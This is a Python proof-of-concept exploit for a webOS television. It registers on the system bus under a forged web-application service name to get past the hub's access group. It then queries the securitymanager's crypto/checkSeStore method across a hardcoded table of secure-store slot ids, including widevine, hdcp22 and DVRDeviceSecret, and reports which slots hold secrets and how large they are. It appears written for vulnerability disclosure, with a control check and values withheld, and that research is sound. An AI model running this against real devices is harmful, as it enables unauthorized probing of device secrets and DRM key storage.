#!/usr/bin/env python3
"""An app reads which secure-store slots exist, and their sizes, through crypto/checkSeStore.

Run this on the television with /usr/bin/python3.10 (or the python3 of the
device), as any user. If you run it as root, every bus call comes from a
forked child that first drops to --uid/--gid (default 505, the uid of the web
application runtime). No step needs root.

crypto/checkSeStore of securitymanager (com.webos.service.sm) takes
{"id": [<slot id>]} and answers keyStatusList[] with isOk and size for each
slot. The handler (SM_CHECKSE_CheckSeStoreData) does no authorization of its
own. The hub gate is the "private" group, which every web application name
com.webos.app.webapphost-* holds. The slot ids are constants in the
_g_SeCheckers table of the securitymanager binary; the default list below is
drawn from that table.
By default the script queries one slot, 484C72CB; --all-slots queries every
slot in the list, one call each, and stops at the first call that the service
does not answer.

The child registers as com.webos.app.webapphost-<nonce>. Then:

  0 control  an ungranted name must be refused by the hub.
  1 bogus    a slot id that is not in the table must not return a size.
  2 slots    one call per slot id. The script prints isOk and size for each.
             If a reply carries an identifier value, the script prints only
             its length. It never prints the value.

PASS means: the bogus id returns no size, and at least one slot returns
isOk:true with a size. The replies differ by slot, so they tell an app which
secrets the device holds and how large each one is.
"""

import argparse
import json
import os
import random
import sys

SM = "com.webos.service.sm"
CHECK_URI = "luna://%s/crypto/checkSeStore" % SM
# Slot ids from the _g_SeCheckers table (entries of 0x44 bytes; the fallback
# checker "none" is left out).
SLOT_IDS = (
    "58022353", "484C72CB", "39009C8B", "34E26C55", "38195B00", "13E46CF3", "C5F8EFA5",
    "12756A31", "692B12F0", "27A03106", "D898E701", "BAE56086", "AEF461A9",
    "51D40B03", "DE90E04E", "3707BCB9", "83A42B89", "7EF627CE", "CEEB38E2", "18DC5BA3",
    "F65F2132", "F7940A65", "80CBB16D", "ED9E0437", "3382732D", "BEDCD7B8", "66B22074",
    "8EA0F671", "CDADDC77", "A4C0986D", "731DDCA0", "F1C04771", "DB2DC3F7", "zgpriv.dat",
    "1D492999", "BCD043CA", "4957E1B4", "RPMB", "widevine", "dtcp", "esn", "hdcp_miracast",
    "hdcp14", "hdcp22", "jpmarlin", "MFi", "uhdcp", "B39E6CB9", "DVRDeviceSecret",
)
BOGUS_ID = "ZZZZZZZZ"
# Hub replies that mean the service did not answer the call.
NO_ANSWER = ("Message status unknown.", "is not running")
DEFAULT_IDS = ("484C72CB",)
SHOWN = ("id", "isOk", "valid", "size", "errorDescription")

# ---------------------------------------------------------------------------
# Minimal luna-service2 client. It uses ctypes only, so nothing is installed
# on the television. The hub finds the role of the caller from
# /proc/<pid>/exe. The shipped role of /usr/bin/python3.10 is
# "type": "regular", so the hub applies the normal access-control groups.
# ---------------------------------------------------------------------------
LS_LIB = "/usr/lib/libluna-service2.so.3"
GLIB_LIB = "/usr/lib/libglib-2.0.so.0"
HUB_DENIAL = "Denied method call"


class Bus(object):
    """One registration on the bus under a chosen service name."""

    def __init__(self, name):
        import ctypes
        self.ct = ctypes
        self.ls = ctypes.CDLL(LS_LIB)
        self.gl = ctypes.CDLL(GLIB_LIB)

        class LSError(ctypes.Structure):
            _fields_ = [("error_code", ctypes.c_int), ("message", ctypes.c_char_p),
                        ("file", ctypes.c_char_p), ("line", ctypes.c_int),
                        ("func", ctypes.c_char_p), ("padding", ctypes.c_void_p),
                        ("magic", ctypes.c_ulong)]

        self.err = LSError()
        self.ls.LSErrorInit(ctypes.byref(self.err))
        self.handle = ctypes.c_void_p()
        if not self.ls.LSRegister(name.encode(), ctypes.byref(self.handle),
                                  ctypes.byref(self.err)):
            raise RuntimeError("LSRegister failed: %s" % self._msg())
        self.gl.g_main_loop_new.restype = ctypes.c_void_p
        self.loop = ctypes.c_void_p(self.gl.g_main_loop_new(None, 0))
        self.ls.LSGmainAttach(self.handle, self.loop, ctypes.byref(self.err))
        self.ls.LSMessageGetPayload.restype = ctypes.c_char_p
        self.replies = []
        reply_t = ctypes.CFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p,
                                   ctypes.c_void_p)
        timer_t = ctypes.CFUNCTYPE(ctypes.c_int, ctypes.c_void_p)
        self._reply_cb = reply_t(self._on_reply)
        self._timer_cb = timer_t(self._on_timeout)

    def _msg(self):
        return (self.err.message or b"").decode("utf-8", "replace")

    def _on_reply(self, _handle, message, _ctx):
        payload = self.ls.LSMessageGetPayload(message) or b""
        self.replies.append(payload.decode("utf-8", "replace"))
        self.gl.g_main_loop_quit(self.loop)
        return True

    def _on_timeout(self, _data):
        self.gl.g_main_loop_quit(self.loop)
        return 0

    def call(self, uri, payload, timeout=15):
        """Return the reply text, or None if no reply came within timeout."""
        ct = self.ct
        self.replies = []
        token = ct.c_ulong(0)
        if not self.ls.LSCallOneReply(self.handle, uri.encode(), payload.encode(),
                                      self._reply_cb, None, ct.byref(token),
                                      ct.byref(self.err)):
            return "CALL-FAILED: " + self._msg()
        timer = self.gl.g_timeout_add_seconds(int(timeout), self._timer_cb, None)
        self.gl.g_main_loop_run(self.loop)
        if self.replies:
            self.gl.g_source_remove(timer)
            return self.replies[0]
        return None


def cap_eff():
    try:
        with open("/proc/self/status") as fh:
            for line in fh:
                if line.startswith("CapEff:"):
                    return line.split()[1]
    except OSError:
        pass
    return "?"


def run_as(uid, gid, work):
    """Run work() in a forked child and return its JSON-safe result.

    If the script runs as root, the child drops to uid/gid (setgroups, setgid,
    setuid) before it does anything. This clears all capabilities. The result
    records the uid and CapEff of the child, so the output shows the drop.
    """
    rfd, wfd = os.pipe()
    pid = os.fork()
    if pid == 0:
        os.close(rfd)
        try:
            if os.getuid() == 0 and uid is not None:
                os.setgroups([])
                os.setgid(gid)
                os.setuid(uid)
            result = {"uid": os.getuid(), "capeff": cap_eff(), "result": work()}
        except BaseException as exc:  # report it; never raise across the fork
            result = {"uid": os.getuid(), "capeff": cap_eff(), "error": repr(exc)}
        os.write(wfd, json.dumps(result).encode())
        os._exit(0)
    os.close(wfd)
    data = b""
    while True:
        chunk = os.read(rfd, 65536)
        if not chunk:
            break
        data += chunk
    os.close(rfd)
    os.waitpid(pid, 0)
    return json.loads(data.decode() or "{}")


def compact(text):
    return "".join((text or "(no reply)").split())


def summarize(reply):
    """isOk, size and the length of any other field, per keyStatusList entry."""
    try:
        doc = json.loads(reply)
    except (TypeError, ValueError):
        return None, compact(reply)
    rows = []
    for e in doc.get("keyStatusList") or []:
        row = {k: e[k] for k in SHOWN if k in e}
        for k, v in e.items():
            if k not in SHOWN:
                row[k] = "<%d chars, value not printed>" % len(str(v))
        rows.append(row)
    top = {k: doc[k] for k in ("returnValue", "errorCode", "errorText") if k in doc}
    return rows, json.dumps(top, sort_keys=True)


def main():
    nonce = "%06x" % random.randrange(1 << 24)
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0],
                                 formatter_class=argparse.RawDescriptionHelpFormatter,
                                 epilog=__doc__.split("\n\n", 1)[1])
    ap.add_argument("--name", default="com.webos.app.webapphost-poc" + nonce,
                    help="service name with the compat private group (default: %(default)s)")
    ap.add_argument("--control-name", default="com.example.nogrant.poc" + nonce,
                    help="service name that no permission file grants")
    ap.add_argument("--ids", default=",".join(DEFAULT_IDS),
                    help="comma-separated slot ids to query (default: %(default)s)")
    ap.add_argument("--all-slots", action="store_true",
                    help="query every slot id in the list above instead of --ids")
    ap.add_argument("--uid", type=int, default=505,
                    help="uid for the calls when run as root (default 505)")
    ap.add_argument("--gid", type=int, default=505,
                    help="gid for the calls when run as root (default 505)")
    args = ap.parse_args()
    ids = list(SLOT_IDS) if args.all_slots else [i for i in args.ids.split(",") if i]

    ctl = run_as(args.uid, args.gid, lambda: Bus(args.control_name).call(
        CHECK_URI, json.dumps({"id": [ids[0]]})))
    print("0 control  uid=%s CapEff=%s name=%s" % (ctl.get("uid"), ctl.get("capeff"),
                                                   args.control_name))
    print("           reply: %s" % compact(ctl.get("result", ctl.get("error"))))
    if HUB_DENIAL not in (ctl.get("result") or ""):
        print("INCONCLUSIVE: the hub did not refuse the control name.")
        return 2

    def attack():
        bus = Bus(args.name)
        out = []
        for sid in [BOGUS_ID] + ids:
            reply = bus.call(CHECK_URI, json.dumps({"id": [sid]}))
            out.append((sid, reply))
            # The service stopped answering: do not continue.
            if reply is None or any(m in reply for m in NO_ANSWER):
                break
        return out

    res = run_as(args.uid, args.gid, attack)
    print("  app      uid=%s CapEff=%s name=%s" % (res.get("uid"), res.get("capeff"), args.name))
    out = res.get("result")
    if out is None:
        print("ERROR: %s" % res.get("error"))
        return 1
    bogus_sized = True
    present = []
    for n, (sid, reply) in enumerate(out):
        rows, top = summarize(reply)
        label = "1 bogus " if n == 0 else "2 slot  "
        print("%s %-16s %s" % (label, sid, top))
        for r in rows or []:
            print("           %s" % json.dumps(r, sort_keys=True))
        sized = any("size" in r for r in rows or [])
        if n == 0:
            bogus_sized = sized
        elif any(r.get("isOk") is True and "size" in r for r in rows or []):
            present.append("%s=%s" % (sid, [r.get("size") for r in rows if "size" in r][0]))
    if out and (out[-1][1] is None or any(m in out[-1][1] for m in NO_ANSWER)):
        print("NOTE: the service did not answer %s; the remaining ids were not queried."
              % out[-1][0])
    print("  slots present (id=size): %s" % (", ".join(present) or "none"))
    if not bogus_sized and present:
        print("PASS: an app identity learned %d populated secure-store slots and their sizes; "
              "the bogus id returned no size." % len(present))
        return 0
    print("FAIL: no slot answered isOk:true with a size, or the bogus id returned a size.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
